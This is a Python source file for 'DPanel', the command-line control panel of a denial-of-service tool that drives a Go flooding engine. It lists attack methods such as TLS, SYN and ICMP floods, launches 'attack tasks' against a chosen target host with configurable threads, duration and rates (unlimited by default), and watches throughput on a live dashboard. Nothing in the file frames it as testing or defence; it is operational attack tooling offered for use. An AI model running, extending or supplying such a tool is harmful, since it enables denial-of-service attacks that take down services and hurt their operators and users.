#!/usr/bin/env python3
"""DPanel CLI — Python command-line front-end for the Go dengine engine.

Run with no arguments for the interactive shell, or pass a subcommand directly:

    python3 cli/ddos_cli.py methods
    python3 cli/ddos_cli.py start tls example.com -t 8 -d 30
    python3 cli/ddos_cli.py status
    python3 cli/ddos_cli.py watch 1
    python3 cli/ddos_cli.py stop t-1
    python3 cli/ddos_cli.py stop all

The interface is rendered with `rich` (banner, spinners, live dashboard,
sparkline). If `rich` is not installed it falls back to plain text.
"""

import argparse
import json
import os
import shlex
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import display  # noqa: E402
from engine_client import EngineClient, EngineError, build_engine  # noqa: E402

VERSION = "1.0.0"


# --------------------------------------------------------------------------
# option parsing helpers
# --------------------------------------------------------------------------
def coerce(value):
    low = value.lower()
    if low in ("true", "yes", "on"):
        return True
    if low in ("false", "no", "off"):
        return False
    try:
        return int(value)
    except ValueError:
        pass
    try:
        return float(value)
    except ValueError:
        return value


def parse_options(pairs):
    opts = {}
    for pair in pairs or []:
        if "=" not in pair:
            raise ValueError("invalid --opt %r (expected key=value)" % pair)
        key, value = pair.split("=", 1)
        key = key.strip()
        if not key:
            raise ValueError("invalid --opt %r (empty key)" % pair)
        opts[key] = coerce(value.strip())
    return opts


# --------------------------------------------------------------------------
# command handlers
# --------------------------------------------------------------------------
def cmd_methods(client, args, json_out):
    methods = client.methods()
    if json_out:
        print(json.dumps(methods, indent=2))
        return 0

    if display.HAS_RICH:
        display.console.print()
        display.console.print(
            display.methods_table(methods),
            # keep the table compact and framed
            justify="left",
        )
        display.console.print()
        display.info(
            "%d methods available · root methods need Linux + root or CAP_NET_RAW"
            % len(methods)
        )
        display.console.print(
            display.Text(
                "  tip: start <method> <target> --opt key=value   (see `help` for all options)",
                style=display.DIM,
            )
        )
    else:
        print(display.methods_table(methods))
        print()
        print("ROOT = needs root / CAP_NET_RAW (Linux only for syn/icmp)")
    return 0


def cmd_start(client, args, json_out):
    try:
        options = parse_options(args.opt)
    except ValueError as exc:
        display.error(str(exc))
        return 2

    with display.spin("arming task"):
        task_id = client.start_task(
            args.method,
            args.target,
            port=args.port,
            threads=args.threads,
            duration=args.duration,
            rate=args.rate,
            options=options,
        )

    if json_out:
        print(json.dumps({"ok": True, "task_id": task_id}))
        return 0

    # Resolve the effective port the engine used (0 = method default).
    port = args.port
    if not port:
        port = display.METHOD_INFO.get(args.method.lower(), ("", 80))[1] or 0

    panel = display.task_launched_panel(
        task_id,
        args.method.lower(),
        args.target,
        port,
        args.threads,
        args.duration,
        args.rate,
        options,
    )
    if display.HAS_RICH:
        display.console.print(panel)
        display.console.print(
            display.Text("  watch it:  ", style=display.DIM)
            + display.Text("watch 1", style="bold " + display.ACCENT)
            + display.Text("    stop:  ", style=display.DIM)
            + display.Text("stop %s" % task_id, style="bold " + display.ACCENT)
        )
    else:
        print(panel)
    return 0


def cmd_stop(client, args, json_out):
    with display.spin("stopping"):
        res = client.stop_task(args.task_id)
    if json_out:
        print(json.dumps(res))
        return 0
    display.success("stopped %d task(s)" % res.get("stopped", 1))
    return 0


def cmd_status(client, args, json_out):
    tasks = client.status()
    if json_out:
        print(json.dumps(tasks, indent=2))
        return 0

    if display.HAS_RICH:
        display.console.print()
        display.console.print(display.summary_panel(tasks))
        if tasks:
            display.console.print(display.tasks_table(tasks))
        else:
            display.console.print(display.no_tasks_panel())
        display.console.print()
    else:
        print(display.summary_panel(tasks))
        print(display.tasks_table(tasks))
    return 0


def cmd_watch(client, args, json_out):
    interval = max(0.2, float(args.interval))
    prev = {}
    history = []
    peak = 0.0
    started = time.time()

    def sample():
        nonlocal peak
        tasks = client.status()
        now = time.time()
        rates = {}
        for t in tasks:
            tid = t.get("id")
            total = t.get("bytes") or 0
            if tid in prev:
                dt = now - prev[tid][0]
                if dt > 0:
                    rates[tid] = max(0.0, (total - prev[tid][1]) / dt)
            prev[tid] = (now, total)
        total_rate = sum(
            rates.get(t.get("id"), 0.0) for t in tasks if t.get("state") == "running"
        )
        peak = max(peak, total_rate)
        history.append(total_rate)
        if len(history) > 240:
            del history[:-240]
        return now, tasks, rates

    def finished(tasks):
        return bool(tasks) and all(t.get("state") != "running" for t in tasks)

    try:
        if json_out:
            while True:
                now, tasks, rates = sample()
                print(json.dumps({"time": now, "tasks": tasks, "rates": rates}))
                sys.stdout.flush()
                if finished(tasks):
                    break
                time.sleep(interval)
            return 0

        if display.HAS_RICH and display.console.is_terminal:
            with display.Live(
                console=display.console, refresh_per_second=12, transient=False
            ) as live:
                while True:
                    _, tasks, rates = sample()
                    live.update(
                        display.dashboard_render(
                            tasks,
                            rates,
                            history,
                            time.time() - started,
                            peak,
                            interval,
                            VERSION,
                        )
                    )
                    if finished(tasks):
                        time.sleep(min(interval, 0.6))
                        break
                    time.sleep(interval)
            print()
            return 0

        # Plain fallback for pipes / terminals without rich.
        while True:
            _, tasks, rates = sample()
            frame = display.dashboard_render(
                tasks, rates, history, time.time() - started, peak, interval, VERSION
            )
            if display.HAS_RICH:
                display.console.print(frame)
            else:
                print(frame)
            print()
            if finished(tasks):
                break
            time.sleep(interval)
        return 0
    except KeyboardInterrupt:
        print()
        return 0


def cmd_shutdown(client, args, json_out):
    with display.spin("stopping engine"):
        client.shutdown()
    if json_out:
        print(json.dumps({"ok": True, "shutdown": True}))
        return 0
    display.success("engine stopped, all tasks cancelled")
    return 0


def cmd_build(client, args, json_out):
    with display.spin("compiling Go engine (this can take a few seconds)"):
        path = build_engine(args.engine) if args.engine else build_engine()
    # A daemon started earlier is still running the previous binary — stop it
    # so the next command spawns the fresh one.
    if client is not None:
        try:
            if client._sock is not None or client._writer is not None:
                client.shutdown()
        except EngineError:
            pass
    if json_out:
        print(json.dumps({"ok": True, "binary": path}))
    else:
        display.success("built %s" % path)
    return 0


def cmd_version(client, args, json_out):
    engine_version = client.ping().get("version", "?")
    if json_out:
        print(json.dumps({"cli": VERSION, "engine": engine_version}))
        return 0
    if display.HAS_RICH:
        display.console.print(display.version_panel(VERSION, engine_version))
    else:
        print(display.version_panel(VERSION, engine_version))
    return 0


HANDLERS = {
    "methods": cmd_methods,
    "start": cmd_start,
    "stop": cmd_stop,
    "status": cmd_status,
    "watch": cmd_watch,
    "build": cmd_build,
    "shutdown": cmd_shutdown,
    "version": cmd_version,
}


def dispatch(client, args):
    handler = HANDLERS.get(args.command)
    if handler is None:
        display.error("unknown command %r" % args.command)
        return 2
    try:
        return handler(client, args, bool(getattr(args, "json", False)))
    except EngineError as exc:
        display.error(str(exc))
        return 1


# --------------------------------------------------------------------------
# argument parser / interactive shell
# --------------------------------------------------------------------------
def build_parser():
    parser = argparse.ArgumentParser(
        prog="dpanel",
        description="DPanel CLI — Python front-end for the Go dengine engine.",
    )
    parser.add_argument("--engine", metavar="PATH", help="path to the dengine binary")
    parser.add_argument("--json", action="store_true", help="print raw JSON output")
    parser.add_argument("--version", action="store_true", help="show version and exit")
    sub = parser.add_subparsers(dest="command")

    sub.add_parser("methods", help="list available attack methods")

    st = sub.add_parser("start", help="start an attack task")
    st.add_argument("method", help="attack method (see `methods`)")
    st.add_argument("target", help="target host or IP")
    st.add_argument("-p", "--port", type=int, default=0, help="target port")
    st.add_argument(
        "-t", "--threads", type=int, default=4, help="worker goroutines (default 4)"
    )
    st.add_argument(
        "-d", "--duration", type=int, default=0, help="seconds, 0 = until stopped"
    )
    st.add_argument(
        "-r", "--rate", type=int, default=0, help="total pps/rps, 0 = unlimited"
    )
    st.add_argument(
        "--opt", action="append", default=[], metavar="KEY=VALUE", help="method option"
    )

    sp = sub.add_parser("stop", help="stop a task by ID, or 'all'")
    sp.add_argument("task_id")

    sub.add_parser("status", help="show task status")

    wt = sub.add_parser("watch", help="live-refresh task status")
    wt.add_argument(
        "interval", nargs="?", type=float, default=1.0, help="refresh seconds"
    )

    sub.add_parser("shutdown", help="stop every task and terminate the engine")
    sub.add_parser("build", help="build the Go engine binary")
    sub.add_parser("version", help="show CLI and engine versions")
    sub.add_parser("shell", help="interactive mode (default)")

    return parser


def run_shell(client, parser):
    if display.HAS_RICH:
        display.console.print()
        display.console.print(
            display.Text("  type ", style=display.DIM)
            + display.Text("help", style="bold " + display.ACCENT2)
            + display.Text(" for commands, ", style=display.DIM)
            + display.Text("methods", style="bold " + display.ACCENT2)
            + display.Text(" to see what's loaded, ", style=display.DIM)
            + display.Text("exit", style="bold " + display.ACCENT2)
            + display.Text(" to quit", style=display.DIM)
        )
        display.console.print()

    while True:
        try:
            if display.HAS_RICH:
                line = display.console.input(display.prompt_label())
            else:
                line = input(" ◈ dpanel > ")
        except (EOFError, KeyboardInterrupt):
            print()
            break
        line = line.strip()
        if not line:
            continue
        if line in ("exit", "quit", "q"):
            break
        if line == "clear":
            os.system("cls" if os.name == "nt" else "clear")
            display.show_banner(VERSION)
            continue
        if line in ("help", "?"):
            if display.HAS_RICH:
                display.console.print(display.help_panel(VERSION))
            else:
                print(display.help_panel(VERSION))
            continue

        try:
            tokens = shlex.split(line)
        except ValueError as exc:
            display.error(str(exc))
            continue
        if tokens and tokens[0] in ("ddos_cli.py", "ddos_cli"):
            tokens = tokens[1:]
        try:
            args = parser.parse_args(tokens)
        except SystemExit:
            continue

        if args.command is None:
            print(display.help_panel(VERSION))
            continue
        if args.command == "shell":
            display.info("already in the shell — type 'help'")
            continue
        if args.command == "build":
            dispatch(client, args)
            try:
                with display.spin("restarting engine"):
                    client.start()
            except EngineError as exc:
                display.error(str(exc))
            continue
        if client._writer is None and client._sock is None:
            try:
                with display.spin("waking engine daemon"):
                    client.start()
            except EngineError as exc:
                display.error(str(exc))
                continue
        dispatch(client, args)
    return 0


def black_zero(argv=None):
    os.system("clear")
    print("\n")
    parser = build_parser()
    args = parser.parse_args(argv)
    if args.version:
        print("DPanel CLI %s" % VERSION)
        return 0
    if args.command is None:
        args.command = "shell"

    if args.command == "build" and not args.json:
        try:
            rc = cmd_build(None, args, False)
        except EngineError as exc:
            display.error(str(exc))
            return 1
        # Stop any daemon still running the previous binary.
        try:
            old = EngineClient(engine_bin=args.engine, auto_build=False)
            old.start()
            old.shutdown()
        except EngineError:
            pass
        return rc

    if args.command == "shell" and not args.json:
        display.splash(VERSION)

    try:
        with display.spin("waking engine daemon"):
            client = EngineClient(engine_bin=args.engine, auto_build=True)
            client.start()
    except EngineError as exc:
        display.error(str(exc))
        return 1

    try:
        if args.command == "shell":
            return run_shell(client, parser)
        return dispatch(client, args)
    finally:
        client.close()


if __name__ == "__main__":
    sys.exit(black_zero())
